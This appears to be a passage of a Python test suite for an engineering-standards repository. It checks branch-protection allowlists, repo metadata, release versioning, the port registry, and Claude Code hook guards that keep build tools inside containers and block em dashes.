import hashlib
import json
import yaml
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]


class StandardsTests(unittest.TestCase):
    def test_package_versions_match(self):
        package = json.loads((ROOT / 'package.json').read_text())
        lock = json.loads((ROOT / 'package-lock.json').read_text())
        self.assertEqual(package['version'], lock['version'])
        self.assertEqual(package['version'], lock['packages']['']['version'])

    def test_existing_package_entry_points_are_present(self):
        package = json.loads((ROOT / 'package.json').read_text())
        for path in [package['main'], *package['files']]:
            with self.subTest(path=path):
                self.assertTrue((ROOT / path).exists())

    def test_flow_json_is_valid(self):
        with (ROOT / 'rules/flow.json').open() as source:
            self.assertIsInstance(json.load(source), dict)

    def test_only_the_owner_merges_into_main(self):
        flow = json.loads((ROOT / 'rules/flow.json').read_text())
        main = flow['branches']['main']['promotion']
        self.assertIs(main['automatic'], False)
        self.assertIs(main['auto_merge_allowed'], False)
        validate = (ROOT / '.github/workflows/shared-validate-pr-base.yml').read_text()
        self.assertIn('github.event.pull_request.auto_merge', validate)
        promote = (ROOT / '.github/workflows/shared-promote-dev-to-stg.yml').read_text()
        self.assertIn('[ "$TARGET_BRANCH" != stg ]', promote)
        for branch, apps in (('stg', ['lumina-w-automerge']), ('main', [])):
            with self.subTest(branch=branch):
                allow = flow['branches'][branch]['push_allowlist']
                self.assertEqual(allow['users'], ['wavival'])
                self.assertEqual(allow['teams'], [])
                self.assertEqual(allow['apps'], apps)
        dev_allow = flow['branches']['dev']['push_allowlist']
        self.assertEqual(dev_allow['users'], ['wavival'])
        self.assertEqual(dev_allow['apps'], ['lumina-w-automerge', 'lumina-w-release'])
        main_only = json.loads((ROOT / 'rules/main-only.json').read_text())['push_allowlist']
        self.assertEqual(main_only['users'], ['wavival'])
        self.assertEqual(main_only['apps'], ['lumina-w-automerge', 'lumina-w-release'])
        for allow in (dev_allow, main_only, *(flow['branches'][b]['push_allowlist'] for b in ('stg', 'main'))):
            with self.subTest(allow=allow['users'] + allow['apps']):
                self.assertNotIn('luminaw-agents', allow['apps'])
        automerge_main = (ROOT / '.github/workflows/automerge-main.yml').read_text()
        self.assertNotIn('WORKFLOW_TOKEN', automerge_main)
        instructions = (ROOT / 'docs/claude-instructions.md').read_text()
        self.assertNotIn('You may merge the PR yourself', instructions)
        sync = (ROOT / '.github/workflows/repo-sync.yml').read_text()
        self.assertIn('"restrictions": None if is_personal(repo) else push_restrictions(cfg)', sync)

    def test_main_only_policy_and_repo_lists(self):
        policy = json.loads((ROOT / 'rules/main-only.json').read_text())
        flow = json.loads((ROOT / 'rules/flow.json').read_text())
        self.assertEqual(policy['branch'], 'main')
        self.assertEqual(policy['default_branch'], 'main')
        self.assertEqual(policy['repo_settings']['allowed_merge_methods'], ['merge'])
        for key in ('require_pull_request', 'enforce_admins', 'restrict_deletion', 'restrict_force_push'):
            with self.subTest(key=key):
                self.assertIs(policy[key], True)
        self.assertEqual(policy['required_approving_review_count'], 0)
        self.assertEqual(flow['chain'][0], 'dev')

        lists, current = {}, None
        for line in (ROOT / '.github/repo-sync.config.yml').read_text().splitlines():
            if line and not line.startswith((' ', '#')):
                current = line.rstrip(':')
                lists.setdefault(current, [])
            elif current and line.startswith('  - '):
                lists[current].append(line[4:].strip())
        flow_repos, main_only = lists['repos'], lists['main_only_repos']
        self.assertTrue(flow_repos and main_only)
        self.assertFalse(set(flow_repos) & set(main_only))
        for repo in main_only:
            with self.subTest(repo=repo):
                self.assertRegex(repo, r'^[^/]+(/[^/]+)?$')
        self.assertIn('wavival/wavival-coding-config', main_only)
        self.assertNotIn('wavival-coding-config', main_only)
        monorepos = {
            repo for repo, entry in json.loads((ROOT / 'rules/repo-metadata.json').read_text())['repos'].items()
            if entry['kind'] == 'monorepo'
        }
        for repo in flow_repos:
            with self.subTest(repo=repo):
                if repo in monorepos:
                    continue
                self.assertRegex(repo, r'-(back|front|page|docs)$|^blog-w$|^luminaw-os-(back|front)$')

    def _managed_repos(self):
        lists, current = {}, None
        for line in (ROOT / '.github/repo-sync.config.yml').read_text().splitlines():
            if line and not line.startswith((' ', '#')):
                current = line.rstrip(':')
                lists.setdefault(current, [])
            elif current and line.startswith('  - '):
                lists[current].append(line[4:].strip())
        return lists['repos'], lists['main_only_repos']

    def test_repo_metadata_is_consistent(self):
        meta = json.loads((ROOT / 'rules/repo-metadata.json').read_text())
        flow_repos, main_only = self._managed_repos()
        # repo-sync never manages the About of a personal repo (owner/name).
        org_repos = {repo for repo in set(flow_repos) | set(main_only) if '/' not in repo}
        self.assertEqual(set(meta['repos']), org_repos)
        self.assertNotIn('coding-config', json.dumps(meta))
        topic = re.compile(r'^[a-z0-9][a-z0-9-]{0,49}$')
        for repo, entry in meta['repos'].items():
            with self.subTest(repo=repo):
                self.assertIn(entry['product'], meta['products'])
                self.assertIn(entry['kind'], meta['kinds'])
                self.assertIn(entry.get('lifecycle', 'active'), meta['lifecycles'])
                self.assertTrue(set(entry['stack']) <= set(meta['stack_topics']), entry['stack'])
                self.assertLessEqual(len(entry['topics']), meta['max_extra_topics'])
                for word in entry['component'].split():
                    self.assertTrue(word[0].isupper(), entry['component'])
                summary = entry['summary']
                self.assertLessEqual(len(summary), meta['max_summary_length'])
                self.assertTrue(summary.endswith('.'), summary)
                self.assertNotIn(chr(0x2014), summary)
                self.assertTrue(entry['website'].startswith('https://'))
                kind = meta['kinds'][entry['kind']]
                category = entry.get('category') or kind['category']
                self.assertIsNotNone(category)
                if 'category' in entry:
                    self.assertIn(entry['category'], meta['tooling_categories'])
                self.assertIsNotNone(entry['website'])
                topics = [meta['org_topic'], meta['products'][entry['product']]['topic'], kind['type'], category,
                          *entry['stack'], *entry['topics']]
                self.assertLessEqual(len(topics), 20)
                for name in topics:
                    self.assertRegex(name, topic)

    def test_repo_sync_builds_the_about_metadata(self):
        workflow = (ROOT / '.github/workflows/repo-sync.yml').read_text()
        block = workflow.split('          def about(repo):\n', 1)[1].split('          def sync_metadata(repo):', 1)[0]
        source = 'def about(repo):\n' + '\n'.join(line[10:] for line in block.splitlines())
        scope = {
            'metadata': json.loads((ROOT / 'rules/repo-metadata.json').read_text()),
            'main_only_repos': {'engineering-standards'},
        }
        exec(source, scope)
        about = scope['about']
        own = about('engineering-standards')
        self.assertEqual(own['description'], 'Lúmina W Engineering Standards: git flow, shared CI/CD workflows, agent rules and project templates.')
        self.assertEqual(own['homepage'], 'https://docs.luminaw.co/standards')
        self.assertEqual(own['topics'][:4], ['luminaw', 'tooling', 'standards', 'github-actions'])
        self.assertEqual(len(own['topics']), len(set(own['topics'])))
        self.assertEqual(own['properties'], {'product': 'luminaw', 'kind': 'tooling', 'flow': 'main-only', 'lifecycle': 'active'})
        back = about('terracore-back')
        self.assertTrue(back['description'].startswith('TerraCore Backend: '))
        self.assertEqual(back['properties']['flow'], 'dev-stg-main')
        self.assertEqual(about('luminaw-os-front')['homepage'], 'https://os.luminaw.co')
        self.assertEqual(about('mikairo-front')['topics'],
                         ['luminaw', 'mikairo', 'frontend', 'pwa', 'react', 'typescript', 'vite', 'tailwindcss', 'habit-tracker'])
        self.assertEqual(about('terracore-back')['topics'][:4], ['luminaw', 'terracore', 'backend', 'api'])
        self.assertIsNone(about('not-a-repo'))
        self.assertIn('private-vulnerability-reporting", method="PUT"', workflow)
        self.assertIn('properties/values", method="PATCH"', workflow)

    def test_contributing_lists_the_enforced_branch_and_commit_values(self):
        env = dict(line.split('=', 1) for line in (ROOT / 'rules/commit-format.env').read_text().splitlines()
                   if line and not line.startswith('#'))
        branch_types = set(json.loads((ROOT / 'rules/flow.json').read_text())['branch_naming']['types'])
        for path in ('CONTRIBUTING.md', 'templates/docs/CONTRIBUTING.md'):
            with self.subTest(path=path):
                text = (ROOT / path).read_text()
                section = text.split('## Branches and commits\n', 1)[1]
                tables = {}
                for heading, body in re.findall(r'\n### ([^\n]+)\n(.*?)(?=\n### |\n## |\Z)', '\n' + section, re.S):
                    tables[heading] = body
                firsts = lambda body, header: [
                    m for m in re.findall(r'^\| `([^`]+)` \|', body.split(header, 1)[1].split('\n\n')[0], re.M)]
                self.assertEqual(set(firsts(tables['Branch names'], '| Type |')) | {'feat'}, branch_types)
                commits = tables['Commit messages']
                self.assertEqual(firsts(commits, '| Type | Use it for |'), env['TYPES'].split(','))
                self.assertEqual(firsts(commits, '| Scope | Area |'), env['SCOPES'].split(','))
                self.assertIn(f"{env['MAX_HEADER']} characters at most", commits)

    def test_renovate_merges_only_through_the_automerge_app(self):
        preset = json.loads((ROOT / 'configs/renovate/default.json').read_text())
        self.assertIs(preset['platformAutomerge'], False)
        self.assertIs(preset['automerge'], False)
        auto = [rule for rule in preset['packageRules'] if rule.get('additionalBranchPrefix') == 'auto-']
        self.assertEqual(len(auto), 1)
        self.assertEqual(set(auto[0]['matchUpdateTypes']), {'patch', 'minor', 'digest', 'pin', 'pinDigest'})
        later = preset['packageRules'][preset['packageRules'].index(auto[0]) + 1:]
        for update in ('major', 'minor'):
            self.assertTrue(any(update in rule.get('matchUpdateTypes', []) and rule.get('additionalBranchPrefix') == '' for rule in later))
        for name in ('automerge-dev.yml', 'automerge-main.yml'):
            workflow = (ROOT / '.github/workflows' / name).read_text()
            self.assertIn("(github.event.pull_request.user.login != 'renovate[bot]' || startsWith(github.event.pull_request.head.ref, 'renovate/auto-'))", workflow)
        template = json.loads((ROOT / 'templates/renovate/renovate.json').read_text())
        self.assertEqual(template['extends'], ['github>lumina-w/engineering-standards//configs/renovate/default.json#vX.Y.Z'])
        group = [r for r in preset['packageRules'] if r.get('groupName') == 'engineering-standards']
        self.assertEqual(group[0]['matchPackageNames'], ['lumina-w/engineering-standards'])
        self.assertTrue(any(r.get('matchManagers') == ['github-actions'] and r.get('enabled') is False for r in preset['packageRules']))
        self.assertNotIn('customManagers', preset)

    def test_merge_release_upgrades_waits_only_while_something_can_change(self):
        pending = self._merge_upgrade_functions()['pending']
        self.assertTrue(pending([]))
        self.assertTrue(pending([{'action': 'wait (BLOCKED, checks PENDING)'}]))
        self.assertTrue(pending([{'action': 'update (BEHIND, checks SUCCESS)'}]))
        self.assertFalse(pending([{'action': 'merge (CLEAN, checks SUCCESS)'}, {'action': 'skip: x'}]))
        release = (ROOT / '.github/workflows/release.yml').read_text()
        self.assertIn('gh workflow run merge-release-upgrades.yml -f wait-minutes=45', release)

    def test_personal_token_failure_does_not_stop_the_org_repos(self):
        for name in ('merge-release-upgrades.yml', 'propagate-release.yml'):
            with self.subTest(workflow=name):
                workflow = yaml.safe_load((ROOT / '.github/workflows' / name).read_text())
                steps = [s for job in workflow['jobs'].values() for s in job['steps']]
                personal = next(s for s in steps if s.get('id') == 'personal-token')
                self.assertTrue(personal.get('continue-on-error'))

    def test_docs_toc_keeps_prettier_padding(self):
        with tempfile.TemporaryDirectory() as tmp:
            doc = Path(tmp) / 'a.md'
            body = '# T\n\nIntro.\n\n## Contents\n\n<!-- toc -->\n{}<!-- tocstop -->\n\n## One\n\n## Two\n'
            for toc in ('\n- [One](#one)\n- [Two](#two)\n\n', '- [One](#one)\n- [Two](#two)\n'):
                with self.subTest(padded=toc.startswith('\n')):
                    doc.write_text(body.format(toc))
                    run = subprocess.run([sys.executable, str(ROOT / 'scripts/docs_toc.py'), str(doc)],
                                         capture_output=True, text=True)
                    self.assertEqual(run.returncode, 0, run.stdout)
            doc.write_text(body.format('\n- [One](#one)\n\n'))
            subprocess.run([sys.executable, str(ROOT / 'scripts/docs_toc.py'), '--fix', str(doc)], check=True,
                           capture_output=True)
            self.assertIn('<!-- toc -->\n\n- [One](#one)\n- [Two](#two)\n\n<!-- tocstop -->', doc.read_text())

    def test_next_version_follows_the_pr_title(self):
        script = ROOT / 'scripts/next_version.py'
        with tempfile.TemporaryDirectory() as tmp:
            work = Path(tmp)
            git = lambda *args: subprocess.run(['git', *args], cwd=work, check=True, capture_output=True)
            git('init', '-q')
            git('-c', 'user.name=t', '-c', 'user.email=t@t', 'commit', '-q', '--allow-empty', '-m', 'x')
            for tag in ('v1.8.0', 'v1.9.1', 'v1.10.0'):
                git('tag', tag)
            def reset(top):
                (work / 'package.json').write_text('{\n  "name": "x",\n  "version": "1.10.0"\n}\n')
                (work / 'package-lock.json').write_text('{\n  "version": "1.10.0",\n  "packages": {\n    "": {\n      "version": "1.10.0"\n    }\n  }\n}\n')
                (work / 'CHANGELOG.md').write_text(f'# Changelog\n\n{top}\n\n- change\n\n## 1.10.0 (2026-12-01)\n\n- old\n')
            run = lambda title, *extra: subprocess.run([sys.executable, str(script), '--title', title, *extra],
                                                       cwd=work, capture_output=True, text=True)
            cases = (('fix(ci): a', '', '1.10.1'), ('docs(docs): a', '', '1.10.1'), ('feat(config): a', '', '1.11.0'),
                     ('feat(config)!: a', '', '2.0.0'), ('fix(ci): a', 'BREAKING CHANGE: x', '2.0.0'),
                     ('fix(ci): a', 'intro\nBREAKING-CHANGE: x', '2.0.0'),
                     ('feat(ci): a', 'explains `!` / `BREAKING CHANGE` major', '1.11.0'))
            for title, body, expected in cases:
                with self.subTest(title=title, body=body):
                    reset('## Unreleased')
                    self.assertEqual(run(title, '--body', body).returncode, 1)
                    out = run(title, '--body', body, '--write')
                    self.assertEqual((out.returncode, out.stdout.strip()), (0, expected))
                    self.assertEqual(json.loads((work / 'package.json').read_text())['version'], expected)
                    lock = json.loads((work / 'package-lock.json').read_text())
                    self.assertEqual((lock['version'], lock['packages']['']['version']), (expected, expected))
                    self.assertRegex((work / 'CHANGELOG.md').read_text(), rf'\n## {re.escape(expected)} \(\d{{4}}-\d{{2}}-\d{{2}}\)\n\n- change\n\n## 1.10.0 ')
                    self.assertEqual(run(title, '--body', body).returncode, 0)
            reset('## Unreleased')
            run('feat(config): a', '--write')
            self.assertEqual(run('fix(ci): a', '--write').stdout.strip(), '1.10.1')
            self.assertIn('## 1.10.1 (', (work / 'CHANGELOG.md').read_text())
            self.assertNotIn('## 1.11.0', (work / 'CHANGELOG.md').read_text())
            reset('## 1.10.0 (2026-12-01)')
            missing = run('fix(ci): a', '--write')
            self.assertEqual(missing.returncode, 1)
            self.assertIn('add "## Unreleased"', missing.stderr)
            self.assertEqual(run('not conventional').returncode, 1)
        workflow = (ROOT / '.github/workflows/version.yml').read_text()
        self.assertIn("github.event.pull_request.user.login != 'renovate[bot]'", workflow)
        self.assertIn('client-id: ${{ vars.RELEASE_APP_CLIENT_ID }}', workflow)
        self.assertIn('TITLE: ${{ github.event.pull_request.title }}', workflow)
        self.assertNotIn('${{ github.event.pull_request.title }}"', workflow)

    def test_environment_registry_is_consistent(self):
        registry = json.loads((ROOT / 'rules/environments.json').read_text())
        self.assertEqual(set(registry['environments']), {'local', 'dev', 'stg', 'prod'})
        roles = registry['roles']
        seen_ports, seen_repos = {}, set()
        db_low, db_high = registry['database_port_range']
        db_blocks = []
        for key, product in registry['products'].items():
            with self.subTest(product=key):
                self.assertRegex(key, r'^[a-z][a-z0-9-]*$')
                low, high = product['database_ports']
                self.assertTrue(db_low <= low <= high <= db_high)
                db_blocks.append((low, high))
                self.assertIn('docs', [service['role'] for service in product['services']])
                self.assertRegex(product['runner_slug'], r'^[a-z][a-z0-9-]*$')
                infrastructure = product['infrastructure']
                self.assertEqual(sorted(item['role'] for item in infrastructure), ['cache', 'db', 'mail'])
                for item in infrastructure:
                    self.assertIn(item['status'], {'active', 'reserved'})
                    self.assertTrue(low <= item['port'] <= high, (key, item))
                    self.assertNotIn(item['port'], seen_ports, (key, item, seen_ports.get(item['port'])))
                    seen_ports[item['port']] = key
                for service in product['services']:
                    role = roles[service['role']]
                    port_range = role['full_stack_port_range'] if service.get('full_stack') else role['port_range']
                    self.assertIn(service['status'], {'active', 'reserved'})
                    if service['status'] == 'active':
                        self.assertTrue(service['repo'], service)
                        # A monorepo lists one service per component folder.
                        place = (service['repo'], service.get('path'))
                        self.assertNotIn(place, seen_repos)
                        seen_repos.add(place)
                    for port in [service['port'], *service.get('extra_ports', [])]:
                        self.assertTrue(port_range[0] <= port <= port_range[1], (key, service))
                        self.assertNotIn(port, seen_ports, (key, service, seen_ports.get(port)))
                        seen_ports[port] = key
                    for environment in ('stg', 'prod'):
                        url = service.get(environment)
                        if url and url != 'package':
                            self.assertRegex(url, r'^https://[a-z0-9.-]+(/api/v[0-9]+)?$')
        db_blocks.sort()
        for (_, previous_high), (next_low, _) in zip(db_blocks, db_blocks[1:]):
            self.assertLess(previous_high, next_low)

    def test_shared_configurations_are_valid_json(self):
        for path in (ROOT / 'configs').rglob('*.json'):
            with self.subTest(path=path):
                self.assertIsInstance(json.loads(path.read_text()), dict)

    def test_claude_instructions_have_one_copy_marker(self):
        marker = '<!-- verbatim-copy-of: wavival-coding-config/claude/CLAUDE.md -->'
        text = (ROOT / 'docs/claude-instructions.md').read_text()
        self.assertEqual(text.count(marker), 1)
        self.assertTrue(text.split(marker, 1)[1].lstrip('\n').startswith('# '))

    def test_contract_checksum(self):
        directory = ROOT / 'contracts/internal-commercial/v1'
        checksum, filename = (directory / 'SHA256SUMS').read_text().split()
        self.assertEqual(hashlib.sha256((directory / filename).read_bytes()).hexdigest(), checksum)

    def test_commit_message_guard(self):
        samples = [('docs(docs): valid message\n', 0), ('feature: invalid\n', 1)]
        with tempfile.TemporaryDirectory() as directory:
            message = Path(directory) / 'message'
            for content, expected in samples:
                with self.subTest(content=content):
                    message.write_text(content)
                    result = subprocess.run(
                        ['bash', str(ROOT / 'hooks/guard_commit_format.sh'), str(message)],
                        cwd=ROOT, capture_output=True, text=True, check=False,
                    )
                    self.assertEqual(result.returncode, expected, result.stdout + result.stderr)

    def test_installer_preserves_unrelated_hook_and_is_idempotent(self):
        with tempfile.TemporaryDirectory() as directory:
            consumer = Path(directory)
            subprocess.run(['git', 'init', '-q', str(consumer)], check=True)
            package = consumer / 'node_modules/@lumina-w/dev-standards'
            package.parent.mkdir(parents=True)
            shutil.copytree(ROOT, package, ignore=shutil.ignore_patterns('.git', 'node_modules', '__pycache__'))
            existing = consumer / '.git/hooks/pre-commit'
            existing.write_text('#!/bin/sh\nexit 0\n')
            for _ in range(2):
                subprocess.run(['bash', str(package / 'setup.sh'), '--manager=none', '--claude'],
                               cwd=consumer, capture_output=True, text=True, check=True)
            self.assertIn('exit 0', existing.read_text())
            self.assertTrue((consumer / '.git/hooks/commit-msg').exists())
            self.assertTrue((consumer / '.claude/standards/claude-hooks/guard_branch_scoped_git.sh').is_file())
            settings = json.loads((consumer / '.claude/settings.json').read_text())
            reference = json.loads((ROOT / 'claude-hooks/settings.json').read_text())
            commands = [hook['command'] for entries in settings['hooks'].values()
                        for entry in entries for hook in entry['hooks']]
            wanted = [hook['command'] for entries in reference['hooks'].values()
                      for entry in entries for hook in entry['hooks']]
            self.assertEqual(sorted(commands), sorted(wanted))

    def test_installer_keeps_existing_claude_settings(self):
        with tempfile.TemporaryDirectory() as directory:
            consumer = Path(directory)
            subprocess.run(['git', 'init', '-q', str(consumer)], check=True)
            package = consumer / 'node_modules/@lumina-w/dev-standards'
            package.parent.mkdir(parents=True)
            shutil.copytree(ROOT, package, ignore=shutil.ignore_patterns('.git', 'node_modules', '__pycache__'))
            (consumer / '.claude').mkdir()
            own = {'permissions': {'allow': ['Bash(ls:*)']}, 'hooks': {'PreToolUse': [
                {'matcher': 'Edit', 'hooks': [{'type': 'command', 'command': 'true'}]}]}}
            (consumer / '.claude/settings.json').write_text(json.dumps(own))
            for _ in range(2):
                subprocess.run(['bash', str(package / 'setup.sh'), '--manager=none'],
                               cwd=consumer, capture_output=True, text=True, check=True)
            settings = json.loads((consumer / '.claude/settings.json').read_text())
            self.assertEqual(settings['permissions'], own['permissions'])
            self.assertEqual(settings['hooks']['PreToolUse'][0], own['hooks']['PreToolUse'][0])
            self.assertEqual(len(settings['hooks']['PreToolUse']), 3)

    def _hook(self, script, payload, env=None):
        clean = {k: v for k, v in os.environ.items()
                 if k not in ('CI', 'GITHUB_ACTIONS', 'CLAUDE_CODE_REMOTE', 'REMOTE_CONTAINERS',
                              'CODESPACES', 'DEVCONTAINER')}
        clean.update(env or {})
        run = subprocess.run(['bash', str(ROOT / script)], input=json.dumps(payload),
                             capture_output=True, text=True, env=clean)
        return json.loads(run.stdout) if run.stdout.strip() else {}

    def test_container_guard_keeps_the_toolchain_off_the_host(self):
        if Path('/.dockerenv').exists() or Path('/run/.containerenv').exists():
            self.skipTest('inside a container the guard allows everything by design')
        with tempfile.TemporaryDirectory() as directory:
            repo = Path(directory)
            subprocess.run(['git', 'init', '-q', str(repo)], check=True)
            decide = lambda command: self._hook('claude-hooks/guard_container_only.sh', {
                'tool_input': {'command': command}, 'cwd': str(repo)}).get(
                'hookSpecificOutput', {}).get('permissionDecision', 'pass')
            self.assertEqual(decide('pnpm test'), 'ask')
            (repo / 'compose.yml').write_text('services: {}\n')
            cases = {
                'pnpm run test': 'deny',
                'cd ui && pnpm exec vitest run': 'deny',
                'FOO=1 npx prettier --check .': 'deny',
                "bash -c 'npm ci'": 'deny',
                'python3 -m pytest -q': 'deny',
                'python3 manage.py migrate': 'deny',
                'timeout 60 node_modules/.bin/eslint .': 'deny',
                'sudo -E uv sync': 'deny',
                "docker compose run --rm ui sh -c 'pnpm test; pnpm lint'": 'pass',
                'docker compose exec api pytest': 'pass',
                'python3 scripts/docs_toc.py --fix': 'pass',
                'git status && ls': 'pass',
                'echo pnpm': 'pass',
                'grep -rn pnpm package.json': 'pass',
            }
            for command, expected in cases.items():
                with self.subTest(command=command):
                    self.assertEqual(decide(command), expected)

    def test_em_dash_guards(self):
        dash = chr(0x2014)
        decide = lambda tool_input: self._hook('claude-hooks/guard_no_em_dash.sh', {
            'tool_input': tool_input, 'cwd': str(ROOT)}).get('hookSpecificOutput', {}).get(
            'permissionDecision', 'pass')
        self.assertEqual(decide({'file_path': 'a.md', 'content': f'a {dash} b'}), 'deny')
        self.assertEqual(decide({'old_string': 'x', 'new_string': f'a{dash}'}), 'deny')
        self.assertEqual(decide({'edits': [{'new_string': 'a'}, {'new_string': dash}]}), 'deny')
        self.assertEqual(decide({'command': f'git commit -m "a {dash} b"'}), 'deny')
        self.assertEqual(decide({'command': "grep -P '\\x{2014}' -r ."}), 'pass')
        self.assertEqual(decide({'file_path': 'a.md', 'content': 'a, b'}), 'pass')
        stop = lambda payload: self._hook('claude-hooks/guard_reply_em_dash.sh', payload)
        self.assertEqual(stop({'last_assistant_message': f'x {dash} y'}).get('decision'), 'block')
        self.assertEqual(stop({'last_assistant_message': f'x {dash} y', 'stop_hook_active': True}), {})
        self.assertEqual(stop({'last_assistant_message': 'x, y'}), {})
        with tempfile.TemporaryDirectory() as directory:
            repo = Path(directory)
            git = lambda *args: subprocess.run(['git', *args], cwd=repo, capture_output=True, text=True)
            git('init', '-q', '-b', 'feature/x')
            (repo / 'old.md').write_text(f'kept {dash}\n')
            git('add', '.')
            git('-c', 'user.name=t', '-c', 'user.email=t@t', 'commit', '-q', '--no-verify', '-m', 'x')
            (repo / 'old.md').write_text(f'kept {dash}\nnew line\n')
            git('add', '.')
            guard = lambda: subprocess.run(['bash', str(ROOT / 'hooks/guard_protected_commit.sh')],
                                           cwd=repo, capture_output=True, text=True)
            self.assertEqual(guard().returncode, 0, 'lines written before the rule do not block')
            (repo / 'new.md').write_text(f'a {dash} b\n')
            git('add', '.')
            blocked = guard()
            self.assertEqual(blocked.returncode, 1)
            self.assertIn('new.md:1', blocked.stderr)

    def test_session_start_injects_the_whole_agent_standard(self):
        with tempfile.TemporaryDirectory() as directory:
            repo = Path(directory)
            subprocess.run(['git', 'init', '-q', str(repo)], check=True)
            (repo / '.agents').mkdir()
            (repo / '.agents/agent-standard.md').write_text('# Agent standard\nRULE-MARKER\n')
            out = self._hook('claude-hooks/inject_agent_standard.sh', {'cwd': str(repo), 'source': 'compact'})
            context = out['hookSpecificOutput']['additionalContext']
            self.assertEqual(out['hookSpecificOutput']['hookEventName'], 'SessionStart')
            self.assertIn('RULE-MARKER', context)
            self.assertIn('session event: compact', context)
            self.assertIn('no Compose file', context)

    def test_vendored_hooks_are_one_list(self):
        setup = (ROOT / 'setup.sh').read_text()
        listed = re.search(r"VENDORED='([^']*)'", setup).group(1).split()
        self.assertEqual(listed, self._propagate_functions()['VENDORED'])
        for name in listed:
            with self.subTest(name=name):
                self.assertTrue((ROOT / name).is_file())
        reference = json.loads((ROOT / 'claude-hooks/settings.json').read_text())
        for entries in reference['hooks'].values():
            for entry in entries:
                for hook in entry['hooks']:
                    script = re.search(r'\.claude/standards/(\S+\.sh)', hook['command']).group(1)
                    self.assertIn(script, listed)
        self.assertNotIn(chr(0x2014), ''.join((ROOT / name).read_text() for name in listed))

    def test_installer_moves_the_old_linked_hooks(self):
        with tempfile.TemporaryDirectory() as directory:
            consumer = Path(directory)
            subprocess.run(['git', 'init', '-q', str(consumer)], check=True)
            package = consumer / 'node_modules/@lumina-w/dev-standards'
            package.parent.mkdir(parents=True)
            shutil.copytree(ROOT, package, ignore=shutil.ignore_patterns('.git', 'node_modules', '__pycache__'))
            (consumer / '.claude/hooks').mkdir(parents=True)
            old = consumer / '.claude/hooks/guard_protected_commit.sh'
            old.symlink_to(package / 'claude-hooks/guard_protected_commit.sh')
            legacy = 'bash "$CLAUDE_PROJECT_DIR"/.claude/hooks/guard_protected_commit.sh'
            (consumer / '.claude/settings.json').write_text(json.dumps({'hooks': {'PreToolUse': [
                {'matcher': 'Bash', 'hooks': [{'type': 'command', 'command': legacy}]}]}}))
            subprocess.run(['bash', str(package / 'setup.sh'), '--manager=none'],
                           cwd=consumer, capture_output=True, text=True, check=True)
            self.assertFalse(old.exists() or old.is_symlink())
            text = (consumer / '.claude/settings.json').read_text()
            self.assertNotIn('/.claude/hooks/', text)
            self.assertIn('/.claude/standards/claude-hooks/guard_protected_commit.sh', text)
            register = self._propagate_functions()['register_hooks']
            reference = json.loads((ROOT / 'claude-hooks/settings.json').read_text())
            migrated = register({'hooks': {'PreToolUse': [
                {'matcher': 'Bash', 'hooks': [{'type': 'command', 'command': legacy}]}]}}, reference)
            self.assertEqual(migrated, register(json.loads(json.dumps(migrated)), reference))
            self.assertNotIn('/.claude/hooks/', json.dumps(migrated))

    def test_agent_standard_workflow_is_reusable_only(self):
        workflow = yaml.safe_load((ROOT / '.github/workflows/shared-agent-standard.yml').read_text())
        self.assertEqual(list(workflow[True]), ['workflow_call'])
        self.assertEqual(set(workflow['jobs']), {'em-dash', 'claude-hooks'})
        text = (ROOT / '.github/workflows/shared-agent-standard.yml').read_text()
        self.assertNotIn(chr(0x2014), text)
        self.assertIn('BASE_SHA: ${{ github.event.pull_request.base.sha }}', text)

    def test_agent_standard_and_templates(self):
        standard = (ROOT / 'docs/agent-standard.md').read_text()
        agents = (ROOT / 'templates/agents/AGENTS.md').read_text()
        claude = (ROOT / 'templates/agents/CLAUDE.md').read_text()
        for name, text in [('standard', standard), ('AGENTS.md', agents), ('CLAUDE.md', claude)]:
            with self.subTest(name=name):
                self.assertNotIn(chr(0x2014), text)
        self.assertIn('.agents/agent-standard.md', agents)
        self.assertIn('@AGENTS.md', claude)
        self.assertIn('@.agents/agent-standard.md', claude)

    def test_node_ci_workflows_can_run_in_the_dev_image(self):
        # Container dependencies standard, rule 6: CI checks run inside the
        # dev image. With test-image-target set, the host jobs are skipped.
        workflows = {
            'shared-ci-vite-react.yml': ['lint-build-test'],
            'shared-ci-astro.yml': ['quality', 'build', 'e2e'],
            'shared-ci-design-system.yml': ['quality', 'a11y'],
            'shared-ci-node.yml': ['verify'],
        }
        for name, host_jobs in workflows.items():
            text = (ROOT / '.github/workflows' / name).read_text()
            with self.subTest(workflow=name):
                self.assertIn('      test-image-target:\n', text)
                self.assertIn('  test-in-image:\n    name: Checks (in image)\n    if: inputs.test-image-target != \'\'\n', text)
                self.assertNotIn('npm ci', text.split('  test-in-image:')[1])
                for job in host_jobs:
                    block = text.split(f'\n  {job}:\n', 1)[1].split('\n    steps:', 1)[0]
                    self.assertIn("if: inputs.test-image-target == ''", block, job)
                if '\n  gate:\n' in text:
                    gate = text.split('\n  gate:\n', 1)[1]
                    self.assertIn('test-in-image]', gate.split('\n    steps:', 1)[0])

    def test_node_ci_workflows_pass_the_node_version_build_argument(self):
        # Container dependencies standard: the Dockerfile receives
        # NODE_VERSION from .nvmrc, passed by CI. Every image build of the
        # Node CI workflows collects it first and hands it to the build.
        for name in ('shared-ci-vite-react.yml', 'shared-ci-astro.yml',
                     'shared-ci-design-system.yml', 'shared-ci-node.yml'):
            text = (ROOT / '.github/workflows' / name).read_text()
            with self.subTest(workflow=name):
                self.assertIn('      node-version-file:\n', text)
                self.assertIn('      build-args:\n', text)
                builds = text.split('uses: docker/build-push-action@v7')
                self.assertGreater(len(builds), 1)
                for before, after in zip(builds, builds[1:]):
                    self.assertIn('name: Collect build arguments', before.rsplit('docker/setup-buildx-action@v4', 1)[-1])
                    self.assertIn('build-args: ${{ steps.build-args.outputs.args }}', after.split('\n      - ', 1)[0])

        text = (ROOT / '.github/workflows/shared-ci-node.yml').read_text()
        step = text.split('name: Collect build arguments', 1)[1].split('        run: |\n', 1)[1]
        script = '\n'.join(line[10:] for line in step.split('\n\n', 1)[0].splitlines())
        with tempfile.TemporaryDirectory() as tmp:
            version_file = Path(tmp) / '.nvmrc'
            output = Path(tmp) / 'output'

            def collect(version, build_args, file=None):
                if version is not None:
                    version_file.write_text(version)
                output.write_text('')
                return subprocess.run(
                    ['bash', '-c', script],
                    env={'PATH': '/usr/bin:/bin', 'GITHUB_OUTPUT': str(output),
                         'VERSION_FILE': file if file is not None else (str(version_file) if version is not None else ''),
                         'BUILD_ARGS': build_args},
                    capture_output=True, text=True,
                )

            result = collect('v24\n', 'FOO=bar\n\n')
